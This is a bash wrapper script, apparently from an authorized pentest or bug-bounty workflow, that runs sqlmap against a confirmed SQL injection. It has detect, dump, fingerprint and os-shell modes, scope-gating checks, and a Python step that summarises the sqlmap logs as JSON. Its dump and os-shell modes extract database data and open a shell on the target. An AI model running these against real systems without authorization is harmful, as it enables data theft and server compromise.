#!/usr/bin/env bash
set -euo pipefail

# =============================================================================
# sqlmap_runner.sh — Safe SQLMap Integration
# Only runs on CONFIRMED SQL injection, never during Phase 1-2 probing.
# Phase 3.5 exploitation tool — used after manual SQLi confirmation.
# =============================================================================

VERSION="1.0.0"
TARGET_URL=""
REQUEST_FILE=""
OUTPUT_DIR=""
MODE="detect"
DBMS=""
COOKIE=""
HEADERS=""
HEADER_ARGS=()
PARAM=""
TECHNIQUE="BEUSTQ"
LEVEL=3
RISK=2
THREADS=1
PROFILE=""
ALLOW_UNSCOPED="no"
ALLOW_OS_SHELL="no"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

usage() {
    cat <<EOF
Usage: $0 --url <target_url> --output-dir <path> [options]

Safe SQLMap integration — only for confirmed SQLi exploitation.

Options:
  --url <url>             Target URL with the vulnerable parameter
  --request-file <file>   Raw HTTP request file (alternative to --url)
  --output-dir <path>     Output directory (required)
  --mode <mode>           Mode: detect | dump | fingerprint | os-shell (default: detect)
  --param <param>         Vulnerable parameter name
  --cookie <cookie>       Session cookie
  --header <header>       Additional header (can repeat)
  --dbms <dbms>           Database type (mysql, postgresql, mssql, oracle, sqlite)
  --technique <types>     SQLMap technique: B=boolean, E=error, U=union, S=stacked, T=time, Q=inline (default: BEUSTQ)
  --level <N>             Test level 1-5 (default: 3)
  --risk <N>              Risk level 1-3 (default: 2)
  --threads <N>           Threads (default: 1)
  --profile <json>        Program profile; target URL is checked by scope_guard
  --allow-unscoped        Explicit opt-out for an authorized lab target (warned)
  --allow-os-shell        Required with --mode os-shell (highest impact)
  --help                  Show this help

SAFETY: This tool MUST ONLY be used on endpoints where SQL injection has been
MANUALLY CONFIRMED by the Worker in Phase 3. Never auto-run sqlmap on all parameters.

Output:
  <output-dir>/sqlmap_output/     — Raw sqlmap output
  <output-dir>/sqlmap_summary.json — Structured results for the Lead
EOF
    exit 0
}

while [[ $# -gt 0 ]]; do
    case "$1" in
        --url) TARGET_URL="$2"; shift 2 ;;
        --request-file) REQUEST_FILE="$2"; shift 2 ;;
        --output-dir) OUTPUT_DIR="$2"; shift 2 ;;
        --mode) MODE="$2"; shift 2 ;;
        --param) PARAM="$2"; shift 2 ;;
        --cookie) COOKIE="$2"; shift 2 ;;
        --header) HEADER_ARGS+=("$2"); shift 2 ;;
        --dbms) DBMS="$2"; shift 2 ;;
        --technique) TECHNIQUE="$2"; shift 2 ;;
        --level) LEVEL="$2"; shift 2 ;;
        --risk) RISK="$2"; shift 2 ;;
        --threads) THREADS="$2"; shift 2 ;;
        --profile) PROFILE="$2"; shift 2 ;;
        --allow-unscoped) ALLOW_UNSCOPED="yes"; shift ;;
        --allow-os-shell) ALLOW_OS_SHELL="yes"; shift ;;
        --help) usage ;;
        *) echo "[ERROR] Unknown flag: $1"; usage ;;
    esac
done

if [[ -z "$TARGET_URL" && -z "$REQUEST_FILE" ]]; then
    echo "[ERROR] --url or --request-file is required"
    usage
fi

if [[ -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] --output-dir is required"
    usage
fi

if [[ "$MODE" = "os-shell" && "$ALLOW_OS_SHELL" != "yes" ]]; then
    echo "[ERROR] --mode os-shell requires --allow-os-shell and explicit operator approval."
    exit 2
fi

if [[ -n "$PROFILE" && -n "$TARGET_URL" ]]; then
    "$SCRIPT_DIR/scope_gate.sh" "$PROFILE" "$TARGET_URL" || exit 1
elif [[ "$ALLOW_UNSCOPED" != "yes" ]]; then
    echo "[ERROR] --profile is required for network tools (or --allow-unscoped for a lab target)."
    echo "        A request-file-only run cannot be scope-checked automatically."
    exit 2
else
    echo "[WARN] running without a machine-checked scope profile"
fi

SQLMAP_DIR="$OUTPUT_DIR/sqlmap_output"
mkdir -p "$SQLMAP_DIR"

echo "============================================"
echo "  SQLMap Runner (Phase 3.5 Exploitation)"
echo "  Mode: $MODE"
echo "============================================"

if ! command -v sqlmap &>/dev/null; then
    echo "[!] sqlmap not found. Install: apt install sqlmap or pip install sqlmap"
    echo "    Recommend: pip install sqlmap"
    exit 1
fi

# Build sqlmap args as an array (never eval user-controlled strings)
SQLMAP_ARGS=(--batch --random-agent)

if [[ -n "$TARGET_URL" ]]; then
    SQLMAP_ARGS+=(-u "$TARGET_URL")
elif [[ -n "$REQUEST_FILE" ]]; then
    SQLMAP_ARGS+=(-r "$REQUEST_FILE")
fi

if [[ -n "$PARAM" ]]; then
    SQLMAP_ARGS+=(-p "$PARAM")
fi

if [[ -n "$COOKIE" ]]; then
    SQLMAP_ARGS+=(--cookie="$COOKIE")
fi

if [[ -n "$DBMS" ]]; then
    SQLMAP_ARGS+=(--dbms="$DBMS")
fi

for header in "${HEADER_ARGS[@]}"; do
    SQLMAP_ARGS+=(-H "$header")
done

SQLMAP_ARGS+=("--technique=$TECHNIQUE")
SQLMAP_ARGS+=("--level=$LEVEL" "--risk=$RISK")
SQLMAP_ARGS+=("--threads=$THREADS")
SQLMAP_ARGS+=("--output-dir=$SQLMAP_DIR")
SQLMAP_ARGS+=(--flush-session)

echo "[*] Running sqlmap..."
echo "  => Mode: $MODE"

case "$MODE" in
    detect)
        echo "  => Detecting injection parameters and database fingerprint..."
        sqlmap "${SQLMAP_ARGS[@]}" --dbs --no-cast 2>/dev/null || true
        ;;
    dump)
        echo "  => Extracting database schema and data..."
        sqlmap "${SQLMAP_ARGS[@]}" --dbs --tables --dump --start=1 --stop=10 2>/dev/null || true
        ;;
    fingerprint)
        echo "  => Database fingerprinting..."
        sqlmap "${SQLMAP_ARGS[@]}" --fingerprint --banner --current-user --current-db --hostname 2>/dev/null || true
        ;;
    os-shell)
        echo "  [!] OS shell mode — HIGH IMPACT. Confirm this is authorized."
        sqlmap "${SQLMAP_ARGS[@]}" --os-shell 2>/dev/null || true
        ;;
    *)
        echo "[ERROR] Unknown mode: $MODE"
        exit 1
        ;;
esac

# =============================================================================
# Process Results
# =============================================================================
echo "[*] Processing sqlmap results..."

python3 <<PYEOF > "$OUTPUT_DIR/sqlmap_summary.json"
import json, os, glob, re

sqlmap_dir = "$SQLMAP_DIR"
summary = {
    "tool": "sqlmap",
    "mode": "$MODE",
    "databases_found": [],
    "tables_found": 0,
    "data_extracted_rows": 0,
    "fingerprint": {},
    "os_access": False,
}

# Parse sqlmap log files for key findings
log_dir = os.path.join(sqlmap_dir, "*.log")
log_files = glob.glob(log_dir) if os.path.exists(sqlmap_dir) else []

for log_file in log_files:
    try:
        with open(log_file, 'r', errors='ignore') as f:
            content = f.read()
            # Find database names
            db_matches = re.findall(r'\[\*\]\s+(\w+)', content)
            summary["databases_found"].extend(db_matches)
            
            # Find table count
            table_matches = re.findall(r'\[(\d+)\s+tables?\]', content)
            if table_matches:
                summary["tables_found"] += sum(int(m) for m in table_matches)
            
            # Find fingerprint info
            banner = re.search(r'banner:\s*[\'"](.+?)[\'"]', content)
            if banner:
                summary["fingerprint"]["banner"] = banner.group(1)
            
            current_db = re.search(r'current database:\s*[\'"](.+?)[\'"]', content)
            if current_db:
                summary["fingerprint"]["current_db"] = current_db.group(1)
            
            current_user = re.search(r'current user:\s*[\'"](.+?)[\'"]', content)
            if current_user:
                summary["fingerprint"]["current_user"] = current_user.group(1)
                
    except:
        continue

summary["databases_found"] = list(set(summary["databases_found"]))

# Check if OS access was achieved
if os.path.exists(os.path.join(sqlmap_dir, "os-shell")):
    summary["os_access"] = True

print(json.dumps(summary, indent=2))
PYEOF

echo "  => Summary: $OUTPUT_DIR/sqlmap_summary.json"
echo ""
echo "============================================"
echo "  SQLMAP RUN COMPLETE"
echo "============================================"
